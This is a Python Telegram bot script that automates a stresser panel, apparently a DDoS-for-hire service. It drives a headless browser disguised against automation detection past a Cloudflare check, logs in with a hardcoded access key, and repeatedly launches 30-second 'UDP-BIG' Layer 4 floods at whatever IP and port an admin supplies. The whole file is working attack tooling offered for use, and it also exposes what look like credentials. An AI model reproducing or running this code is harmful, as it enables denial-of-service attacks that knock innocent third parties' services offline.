#!/usr/bin/env python3
"""
RETROSTRESS BOT - UPDATED WITH UDP-BIG
Exactly as per latest screenshot
"""

import os
import sys
import time
import threading
import logging
import subprocess

# ============ AUTO-INSTALL ============
def install_deps():
    try:
        subprocess.check_call([sys.executable, "-m", "pip", "install", "--upgrade", "pip"])
        subprocess.check_call([sys.executable, "-m", "pip", "install", "pyTelegramBotAPI", "selenium", "webdriver-manager"])
        subprocess.check_call(["sudo", "apt-get", "update"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        subprocess.check_call(["sudo", "apt-get", "install", "-y", "chromium-browser", "chromium-chromedriver"], 
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        return True
    except:
        return False

try:
    import telebot
    from selenium import webdriver
    from selenium.webdriver.chrome.options import Options
    from selenium.webdriver.chrome.service import Service
    from selenium.webdriver.common.by import By
    from selenium.webdriver.support.ui import WebDriverWait
    from selenium.webdriver.support import expected_conditions as EC
    from selenium.webdriver.support.ui import Select
    from selenium.webdriver.common.keys import Keys
    from selenium.common.exceptions import TimeoutException, NoSuchElementException
    from webdriver_manager.chrome import ChromeDriverManager
except ImportError:
    print("📦 Installing dependencies...")
    install_deps()
    import telebot
    from selenium import webdriver
    from selenium.webdriver.chrome.options import Options
    from selenium.webdriver.chrome.service import Service
    from selenium.webdriver.common.by import By
    from selenium.webdriver.support.ui import WebDriverWait
    from selenium.webdriver.support import expected_conditions as EC
    from selenium.webdriver.support.ui import Select
    from selenium.webdriver.common.keys import Keys
    from selenium.common.exceptions import TimeoutException, NoSuchElementException
    from webdriver_manager.chrome import ChromeDriverManager

# ============ CONFIG ============
BOT_TOKEN = os.environ.get("8857682534:AAHhle61GSGJqF-63n0XB09mGbKuqkxsa2A")
ADMIN_IDS = ["1587716218", "7991089626"]

PANEL_URL = "https://retrostress.net/panel"
ACCESS_KEY = "4be65d3b3adc48d38be8c37245c8e61fba1fc4efc2114149a2adbdc2a8439946"

# ⚡ SCREENSHOT KE HISAAB SE - UDP-BIG!
METHOD = "UDP-BIG"
DURATION = "30"
PORT = "80"

attack = {"running": False, "target": "", "port": "", "stop": False, "count": 0, "chat_id": None, "msg_id": None, "thread": None}

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(message)s')
logger = logging.getLogger(__name__)

# ============ CHROME DRIVER ============
def get_driver():
    options = Options()
    options.add_argument('--headless=new')
    options.add_argument('--no-sandbox')
    options.add_argument('--disable-dev-shm-usage')
    options.add_argument('--window-size=1920,1080')
    options.add_argument('--disable-gpu')
    options.add_argument('--disable-blink-features=AutomationControlled')
    options.add_argument('--user-agent=Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36')
    options.add_experimental_option("excludeSwitches", ["enable-automation"])
    options.add_experimental_option('useAutomationExtension', False)
    
    methods = [
        lambda: webdriver.Chrome(service=Service(ChromeDriverManager().install()), options=options),
        lambda: webdriver.Chrome(service=Service("/usr/bin/chromedriver"), options=options),
        lambda: webdriver.Chrome(service=Service("/usr/lib/chromium-browser/chromedriver"), options=options),
        lambda: webdriver.Chrome(options=options)
    ]
    
    for method in methods:
        try:
            driver = method()
            driver.execute_script("Object.defineProperty(navigator, 'webdriver', {get: () => undefined})")
            return driver
        except:
            continue
    raise Exception("❌ ChromeDriver not found!")

# ============ HELPER FUNCTIONS ============
def find_any(driver, selectors, timeout=10):
    for selector in selectors:
        try:
            el = WebDriverWait(driver, timeout).until(
                EC.presence_of_element_located((By.XPATH, selector))
            )
            driver.execute_script("arguments[0].scrollIntoView(true);", el)
            time.sleep(0.3)
            return el
        except:
            continue
    return None

def click_any(driver, selectors, timeout=10):
    el = find_any(driver, selectors, timeout)
    if el:
        try:
            el.click()
            return True
        except:
            try:
                driver.execute_script("arguments[0].click();", el)
                return True
            except:
                pass
    return False

def send_any(driver, selectors, text, timeout=10):
    el = find_any(driver, selectors, timeout)
    if el:
        try:
            el.clear()
            el.send_keys(text)
            return True
        except:
            pass
    return False

# ============ COMPLETE FORM FILL (EXACTLY AS SCREENSHOT) ============
def fill_test_form(driver, target, port):
    """Fill form exactly as per screenshot"""
    
    logger.info("="*50)
    logger.info("📝 Filling Test Form (As per Screenshot)")
    logger.info("="*50)
    
    # ----------------------------------------------------------------
    # 1. SELECT LAYER - LAYER 4
    # ----------------------------------------------------------------
    logger.info("🔘 1. Selecting LAYER 4...")
    layer_selectors = [
        "//*[contains(text(), 'LAYER 4')]",
        "//*[contains(text(), 'Layer 4')]",
        "//button[contains(text(), '4')]",
        "//span[contains(text(), '4')]",
        "//td[contains(text(), 'LAYER 4')]"
    ]
    click_any(driver, layer_selectors, timeout=5)
    time.sleep(0.5)
    
    # ----------------------------------------------------------------
    # 2. TARGET_IP
    # ----------------------------------------------------------------
    logger.info(f"🎯 2. Entering Target IP: {target}")
    ip_selectors = [
        "//input[contains(@placeholder, 'IP')]",
        "//input[contains(@placeholder, 'ip')]",
        "//input[contains(@placeholder, 'target')]",
        "//input[contains(@name, 'target')]",
        "//input[contains(@id, 'target')]",
        "//input[@type='text'][1]"
    ]
    send_any(driver, ip_selectors, target)
    time.sleep(0.5)
    
    # ----------------------------------------------------------------
    # 3. PORT
    # ----------------------------------------------------------------
    logger.info(f"🔌 3. Entering Port: {port}")
    port_selectors = [
        "//input[contains(@placeholder, 'Port')]",
        "//input[contains(@placeholder, 'port')]",
        "//input[contains(@name, 'port')]",
        "//input[contains(@id, 'port')]",
        "//input[@type='text'][2]"
    ]
    send_any(driver, port_selectors, port)
    time.sleep(0.5)
    
    # ----------------------------------------------------------------
    # 4. FILTER - UDP (Screenshot me UDP hai)
    # ----------------------------------------------------------------
    logger.info("🔄 4. Selecting UDP filter...")
    udp_selectors = [
        "//*[contains(text(), 'UDP') and not(contains(text(), 'UDP-BIG'))]",
        "//label[contains(text(), 'UDP')]",
        "//span[contains(text(), 'UDP')]",
        "//button[contains(text(), 'UDP')]",
        "//td[contains(text(), 'UDP')]"
    ]
    click_any(driver, udp_selectors, timeout=3)
    time.sleep(0.5)
    
    # ----------------------------------------------------------------
    # 5. TEST METHOD - UDP-BIG (Screenshot me UDP-BIG hai!)
    # ----------------------------------------------------------------
    logger.info(f"⚡ 5. Selecting Method: {METHOD}")
    
    # Try dropdown first
    try:
        select_el = WebDriverWait(driver, 5).until(
            EC.presence_of_element_located((By.TAG_NAME, "select"))
        )
        Select(select_el).select_by_visible_text(METHOD)
        logger.info(f"✅ Method: {METHOD}")
    except:
        # Try clicking on UDP-BIG
        method_selectors = [
            f"//*[contains(text(), '{METHOD}')]",
            f"//option[contains(text(), '{METHOD}')]",
            "//input[contains(@placeholder, 'Method')]"
        ]
        if not click_any(driver, method_selectors, timeout=3):
            # Try typing
            send_any(driver, method_selectors, METHOD)
    time.sleep(0.5)
    
    # ----------------------------------------------------------------
    # 6. REGULATION - ALL (Screenshot me ALL hai)
    # ----------------------------------------------------------------
    logger.info("🌍 6. Selecting Regulation: ALL")
    reg_selectors = [
        "//*[contains(text(), 'ALL') and not(contains(text(), 'worldwide'))]",
        "//button[contains(text(), 'ALL')]",
        "//span[contains(text(), 'ALL')]",
        "//td[contains(text(), 'ALL')]"
    ]
    click_any(driver, reg_selectors, timeout=3)
    time.sleep(0.5)
    
    # ----------------------------------------------------------------
    # 7. DURATION - 30
    # ----------------------------------------------------------------
    logger.info(f"⏱️ 7. Setting Duration: {DURATION}s")
    duration_selectors = [
        "//input[contains(@placeholder, 'Duration')]",
        "//input[contains(@placeholder, 'duration')]",
        "//input[contains(@placeholder, 'Time')]",
        "//input[contains(@name, 'duration')]",
        "//input[contains(@id, 'duration')]"
    ]
    send_any(driver, duration_selectors, DURATION)
    time.sleep(0.5)
    
    # ----------------------------------------------------------------
    # 8. CONCURRENTS - 1
    # ----------------------------------------------------------------
    logger.info("📊 8. Setting Concurrency: 1")
    conc_selectors = [
        "//input[contains(@placeholder, 'Concurrent')]",
        "//input[contains(@placeholder, 'concurrent')]",
        "//input[contains(@name, 'concurrent')]",
        "//input[contains(@id, 'concurrent')]"
    ]
    send_any(driver, conc_selectors, "1")
    time.sleep(0.5)
    
    # ----------------------------------------------------------------
    # 9. EXECUTE_TEST
    # ----------------------------------------------------------------
    logger.info("🚀 9. Clicking EXECUTE_TEST...")
    
    execute_selectors = [
        "//button[contains(text(), 'EXECUTE_TEST')]",
        "//button[contains(text(), 'Execute')]",
        "//button[contains(text(), 'START')]",
        "//button[contains(text(), 'Start')]",
        "//button[@type='submit']",
        "//button[contains(@class, 'execute')]",
        "//button"
    ]
    
    if click_any(driver, execute_selectors, timeout=10):
        logger.info("✅ EXECUTE_TEST clicked!")
    else:
        driver.execute_script("""
            var btns = document.querySelectorAll('button');
            for(var i=0; i<btns.length; i++) {
                if(btns[i].innerText.includes('EXECUTE') || btns[i].innerText.includes('Execute')) {
                    btns[i].click();
                    break;
                }
            }
        """)
        logger.info("✅ EXECUTE via JS!")
    
    time.sleep(5)
    return True

# ============ COMPLETE ATTACK FUNCTION ============
def automate_attack(target, port):
    """Complete automation - all 3 steps"""
    driver = None
    try:
        driver = get_driver()
        
        # ============================================================
        # STEP 1: AUTHENTICATION PAGE
        # ============================================================
        logger.info("="*50)
        logger.info("📍 STEP 1: Authentication Page")
        logger.info("="*50)
        
        driver.get(PANEL_URL)
        time.sleep(5)
        
        # Cloudflare bypass
        for i in range(30):
            if "Just a moment" in driver.title or "Checking" in driver.page_source:
                logger.info(f"⏳ Cloudflare... {i+1}/30")
                time.sleep(3)
                driver.refresh()
            else:
                break
        
        driver.save_screenshot("step1_auth.png")
        
        # Authentication
        if "AUTHENTICATION" in driver.page_source or "authenticate" in driver.page_source.lower():
            logger.info("🔐 Authentication page detected")
            
            input_selectors = [
                "//input[@type='text']",
                "//input[@type='password']",
                "//input"
            ]
            send_any(driver, input_selectors, ACCESS_KEY)
            time.sleep(1)
            
            btn_selectors = [
                "//button[contains(text(), 'AUTHENTICATE')]",
                "//button[contains(text(), 'Authenticate')]",
                "//button[@type='submit']",
                "//button"
            ]
            click_any(driver, btn_selectors)
            time.sleep(5)
            driver.save_screenshot("step1_auth_done.png")
        
        # ============================================================
        # STEP 2: DASHBOARD - START TEST
        # ============================================================
        logger.info("="*50)
        logger.info("📍 STEP 2: Dashboard - START TEST")
        logger.info("="*50)
        
        time.sleep(3)
        driver.save_screenshot("step2_dashboard.png")
        
        start_selectors = [
            "//*[contains(text(), 'START TEST')]",
            "//*[contains(text(), 'Start Test')]",
            "//*[contains(text(), 'New Test')]",
            "//*[contains(text(), 'LAUNCH FORM')]",
            "//button[contains(text(), 'Start')]",
            "//button[contains(text(), 'New')]"
        ]
        
        if click_any(driver, start_selectors, timeout=10):
            logger.info("✅ START TEST clicked!")
        else:
            # JS click
            driver.execute_script("""
                var els = document.querySelectorAll('*');
                for(var i=0; i<els.length; i++) {
                    if(els[i].innerText && els[i].innerText.includes('START TEST')) {
                        els[i].click();
                        break;
                    }
                }
            """)
        
        time.sleep(5)
        driver.save_screenshot("step2_after_start.png")
        
        # ============================================================
        # STEP 3: TEST FORM - FILL AND EXECUTE
        # ============================================================
        logger.info("="*50)
        logger.info("📍 STEP 3: Test Form - Fill & Execute")
        logger.info("="*50)
        
        time.sleep(3)
        driver.save_screenshot("step3_test_form.png")
        
        # Fill form
        fill_test_form(driver, target, port)
        
        driver.save_screenshot("step3_executed.png")
        
        # ============================================================
        # FINAL SCREENSHOT
        # ============================================================
        filename = f"attack_{target}_{port}_{int(time.time())}.png"
        driver.save_screenshot(filename)
        logger.info(f"📸 Final screenshot: {filename}")
        
        driver.quit()
        return True, filename
        
    except Exception as e:
        logger.error(f"❌ Error: {e}")
        if driver:
            try:
                driver.save_screenshot(f"error_{int(time.time())}.png")
                driver.quit()
            except:
                pass
        return False, str(e)[:200]

# ============ ATTACK LOOP ============
def attack_loop():
    bot = telebot.TeleBot(BOT_TOKEN)
    while not attack["stop"]:
        attack["count"] += 1
        count = attack["count"]
        target, port = attack["target"], attack["port"]
        
        try:
            bot.edit_message_text(
                chat_id=attack["chat_id"],
                message_id=attack["msg_id"],
                text=f"🟢 **Attack #{count}** starting...\n🎯 `{target}:{port}`\n📍 Auth → Dashboard → Execute\n⚡ `{METHOD}`"
            )
        except:
            pass
        
        success, result = automate_attack(target, port)
        
        if success and os.path.exists(result):
            with open(result, 'rb') as f:
                bot.send_photo(
                    attack["chat_id"], f,
                    caption=f"✅ **Attack #{count} Launched!**\n🎯 `{target}:{port}`\n⚡ `{METHOD}` | ⏱ `{DURATION}s`\n📍 All steps completed!"
                )
            os.remove(result)
            status_text = f"🟢 **Attack #{count}** - ✅ Launched!\n🎯 `{target}:{port}`\n⏳ Next in 5s..."
        else:
            status_text = f"🟢 **Attack #{count}** - ❌ Failed\n⚠️ {result[:50]}\n⏳ Retrying in 5s..."
        
        try:
            bot.edit_message_text(
                chat_id=attack["chat_id"],
                message_id=attack["msg_id"],
                text=status_text
            )
        except:
            pass
        
        for _ in range(5):
            if attack["stop"]:
                break
            time.sleep(1)
    
    attack["running"] = False
    try:
        bot.edit_message_text(
            chat_id=attack["chat_id"],
            message_id=attack["msg_id"],
            text=f"🔴 **Attack Stopped**\n🎯 `{attack['target']}:{attack['port']}`\n📊 Total: `{attack['count']}`"
        )
    except:
        pass

# ============ BOT COMMANDS ============
bot = telebot.TeleBot(BOT_TOKEN)

@bot.message_handler(commands=['start', 'help'])
def cmd_start(message):
    bot.reply_to(message,
        f"🤖 **RetroStress Bot**\n\n"
        f"📍 **3-Step Automation:**\n"
        f"1️⃣ Authentication\n"
        f"2️⃣ Dashboard → START TEST\n"
        f"3️⃣ Test Form → EXECUTE_TEST\n\n"
        f"⚡ **Method:** `{METHOD}`\n"
        f"⏱ **Duration:** `{DURATION}s`\n"
        f"🌐 **Panel:** `{PANEL_URL}`\n\n"
        f"**Commands:**\n"
        f"`/attack <IP> <PORT>` - Start attack\n"
        f"`/stop` - Stop attack\n"
        f"`/status` - Check status\n"
        f"`/ping` - Ping bot")

@bot.message_handler(commands=['attack'])
def cmd_attack(message):
    uid = str(message.chat.id)
    if uid not in ADMIN_IDS:
        bot.reply_to(message, "❌ Unauthorized!")
        return
    
    if attack["running"]:
        bot.reply_to(message, "⚠️ Attack already running! Use /stop")
        return
    
    parts = message.text.split()
    if len(parts) != 3:
        bot.reply_to(message, f"❌ Usage: `/attack <IP> <PORT>`\nExample: `/attack 1.2.3.4 80`")
        return
    
    target, port = parts[1], parts[2]
    
    attack["running"] = True
    attack["stop"] = False
    attack["target"] = target
    attack["port"] = port
    attack["count"] = 0
    attack["chat_id"] = message.chat.id
    
    msg = bot.reply_to(message,
        f"🚀 **Starting Attack**\n🎯 `{target}:{port}`\n⚡ `{METHOD}` | ⏱ `{DURATION}s`\n📍 3 steps: Auth → Dashboard → Execute"
    )
    attack["msg_id"] = msg.message_id
    
    thread = threading.Thread(target=attack_loop, daemon=True)
    attack["thread"] = thread
    thread.start()

@bot.message_handler(commands=['stop'])
def cmd_stop(message):
    uid = str(message.chat.id)
    if uid not in ADMIN_IDS:
        bot.reply_to(message, "❌ Unauthorized!")
        return
    if not attack["running"]:
        bot.reply_to(message, "❌ No attack running!")
        return
    attack["stop"] = True
    bot.reply_to(message,
        f"🛑 **Stopping...**\n🎯 `{attack['target']}:{attack['port']}`\n📊 Attacks: `{attack['count']}`"
    )

@bot.message_handler(commands=['status'])
def cmd_status(message):
    uid = str(message.chat.id)
    if uid not in ADMIN_IDS:
        bot.reply_to(message, "❌ Unauthorized!")
        return
    if attack["running"]:
        bot.reply_to(message,
            f"🟢 **Attack Running**\n🎯 `{attack['target']}:{attack['port']}`\n📊 Attacks: `{attack['count']}`\n⚡ `{METHOD}`"
        )
    else:
        bot.reply_to(message, "🔴 No attack running")

@bot.message_handler(commands=['ping'])
def cmd_ping(message):
    status = "🟢 Active" if attack["running"] else "🔴 Idle"
    bot.reply_to(message, f"🏓 Pong! {status}\n⚡ `{METHOD}` | 3-step automation")

@bot.message_handler(commands=['id'])
def cmd_id(message):
    bot.reply_to(message, f"🆔 `{message.chat.id}`")

# ============ MAIN ============
if __name__ == "__main__":
    print("="*60)
    print("🤖 RETROSTRESS BOT - UDP-BIG VERSION")
    print("="*60)
    print("📍 Step 1: Authentication Page")
    print("📍 Step 2: Dashboard → START TEST")
    print("📍 Step 3: Test Form → EXECUTE_TEST")
    print("="*60)
    print(f"⚡ Method: {METHOD} (As per screenshot)")
    print(f"⏱ Duration: {DURATION}s")
    print(f"🌐 Panel: {PANEL_URL}")
    print("="*60)
    print("Commands: /attack /stop /status /ping")
    print("✅ Bot Running...")
    print("="*60)
    
    while True:
        try:
            bot.polling(none_stop=True, interval=0, timeout=30)
        except Exception as e:
            print(f"⚠️ Error: {e}")
            time.sleep(5)
